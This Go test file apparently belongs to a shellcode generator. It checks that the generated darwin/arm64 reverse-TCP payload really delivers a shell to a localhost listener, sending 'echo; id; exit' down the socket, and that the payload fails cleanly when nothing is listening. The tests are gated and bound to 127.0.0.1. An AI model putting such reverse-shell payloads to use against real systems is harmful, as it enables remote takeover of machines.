package scgen

// THE TEST BEHIND "executed" FOR reverse-tcp.
//
// A KAT proves the bytes are the instructions I meant. It does not prove a
// shell arrives. This starts a real listener, runs the generated payload
// through the same MAP_JIT harness the exec stub uses, accepts the connection,
// and talks to the shell on the other end — so the claim rests on a command
// executed on the far side of a socket, not on an assertion about bytes.
//
// GATED (RD_SCGEN_EXEC=1), darwin/arm64 only, clang required. Everywhere else
// it SKIPS and says why, rather than letting the "executed" tier look verified
// on a machine that never ran it.
//
// The listener binds 127.0.0.1 only. Nothing leaves the host.

import (
	"bufio"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func TestDarwinARM64ReverseTCPActuallyGetsAShell(t *testing.T) {
	if os.Getenv("RD_SCGEN_EXEC") != "1" {
		t.Skip("executes generated shellcode; set RD_SCGEN_EXEC=1 to run it")
	}
	if runtime.GOOS != "darwin" || runtime.GOARCH != "arm64" {
		t.Skipf("the darwin/arm64 stub can only run on darwin/arm64, not on %s/%s",
			runtime.GOOS, runtime.GOARCH)
	}
	if _, err := exec.LookPath("clang"); err != nil {
		t.Skip("no clang on this host; the harness cannot be built")
	}

	// 127.0.0.1 with port 0: the kernel picks a free port and nothing is
	// reachable from off-host.
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	port := ln.Addr().(*net.TCPAddr).Port

	res, err := Generate(Spec{
		OS: "darwin", Arch: "arm64", Payload: PayloadReverseTCP,
		LHost: "127.0.0.1", LPort: port,
	})
	if err != nil {
		t.Fatal(err)
	}

	dir := t.TempDir()
	binPath := filepath.Join(dir, "harness")
	cPath := filepath.Join(dir, "harness.c")
	if err := os.WriteFile(cPath, []byte(harnessC), 0o600); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command("clang", "-O0", "-o", binPath, cPath).CombinedOutput(); err != nil {
		t.Fatalf("building the harness failed: %v\n%s", err, out)
	}
	scPath := filepath.Join(dir, "sc.bin")
	if err := os.WriteFile(scPath, res.Code, 0o600); err != nil {
		t.Fatal(err)
	}

	cmd := exec.Command(binPath, scPath)
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = cmd.Process.Kill(); _, _ = cmd.Process.Wait() }()

	// A connection arriving at all is already most of the claim: it means
	// socket() and connect() ran with the sockaddr this package built.
	type acc struct {
		c   net.Conn
		err error
	}
	ch := make(chan acc, 1)
	go func() { c, err := ln.Accept(); ch <- acc{c, err} }()

	var conn net.Conn
	select {
	case a := <-ch:
		if a.err != nil {
			t.Fatalf("accept failed: %v", a.err)
		}
		conn = a.c
	case <-time.After(15 * time.Second):
		t.Fatal("no connection within 15 s — socket() or connect() did not run, or the " +
			"sockaddr_in is wrong (check the first two bytes: darwin wants 10 02)")
	}
	defer conn.Close()

	// And now the part that proves a SHELL is on the other end with its three
	// standard descriptors on the socket: a command goes down the wire and its
	// output comes back up the same socket.
	marker := fmt.Sprintf("RD-REVTCP-%d", port)
	if err := conn.SetDeadline(time.Now().Add(15 * time.Second)); err != nil {
		t.Fatal(err)
	}
	if _, err := fmt.Fprintf(conn, "echo %s; id; exit\n", marker); err != nil {
		t.Fatalf("writing to the shell failed: %v", err)
	}

	var got strings.Builder
	sc := bufio.NewScanner(conn)
	for sc.Scan() {
		got.WriteString(sc.Text())
		got.WriteString("\n")
	}
	out := got.String()

	if !strings.Contains(out, marker) {
		t.Errorf("the marker %q did not come back; stdout is not on the socket.\ngot:\n%s",
			marker, out)
	}
	if !strings.Contains(out, "uid=") {
		t.Errorf("`id` produced no uid= line, so a shell did not execute the command.\ngot:\n%s", out)
	}
	if t.Failed() {
		return
	}
	t.Logf("shell on the socket: marker returned and `id` answered\n%s", strings.TrimSpace(out))
}

// FALSIFICATION of the test above: with nothing listening, the payload must NOT
// produce a shell. Without this, a harness that happened to exit 0 for an
// unrelated reason would look like a pass.
func TestDarwinARM64ReverseTCPFailsWithNoListener(t *testing.T) {
	if os.Getenv("RD_SCGEN_EXEC") != "1" {
		t.Skip("executes generated shellcode; set RD_SCGEN_EXEC=1 to run it")
	}
	if runtime.GOOS != "darwin" || runtime.GOARCH != "arm64" {
		t.Skip("darwin/arm64 only")
	}
	if _, err := exec.LookPath("clang"); err != nil {
		t.Skip("no clang on this host")
	}

	// Bind, read the port, then close it — so the port is almost certainly free
	// and nothing is listening on it.
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := ln.Addr().(*net.TCPAddr).Port
	_ = ln.Close()

	res, err := Generate(Spec{
		OS: "darwin", Arch: "arm64", Payload: PayloadReverseTCP,
		LHost: "127.0.0.1", LPort: port,
	})
	if err != nil {
		t.Fatal(err)
	}

	dir := t.TempDir()
	binPath := filepath.Join(dir, "harness")
	cPath := filepath.Join(dir, "harness.c")
	if err := os.WriteFile(cPath, []byte(harnessC), 0o600); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command("clang", "-O0", "-o", binPath, cPath).CombinedOutput(); err != nil {
		t.Fatalf("building the harness failed: %v\n%s", err, out)
	}
	scPath := filepath.Join(dir, "sc.bin")
	if err := os.WriteFile(scPath, res.Code, 0o600); err != nil {
		t.Fatal(err)
	}

	// The stub exits 1 when connect() fails. It must NOT reach execve, and it
	// must not hang: one connect, no retry, which is exactly the documented
	// rest-gap being demonstrated rather than asserted.
	cmd := exec.Command(binPath, scPath)
	done := make(chan error, 1)
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	go func() { done <- cmd.Wait() }()
	select {
	case err := <-done:
		if err == nil {
			t.Error("the payload exited 0 with nothing listening, which means it did not take " +
				"the failure path")
		}
	case <-time.After(10 * time.Second):
		_ = cmd.Process.Kill()
		t.Error("the payload is still running after 10 s with nothing listening — it is " +
			"retrying or blocking, which contradicts the documented \"one connect, no retry\"")
	}
}
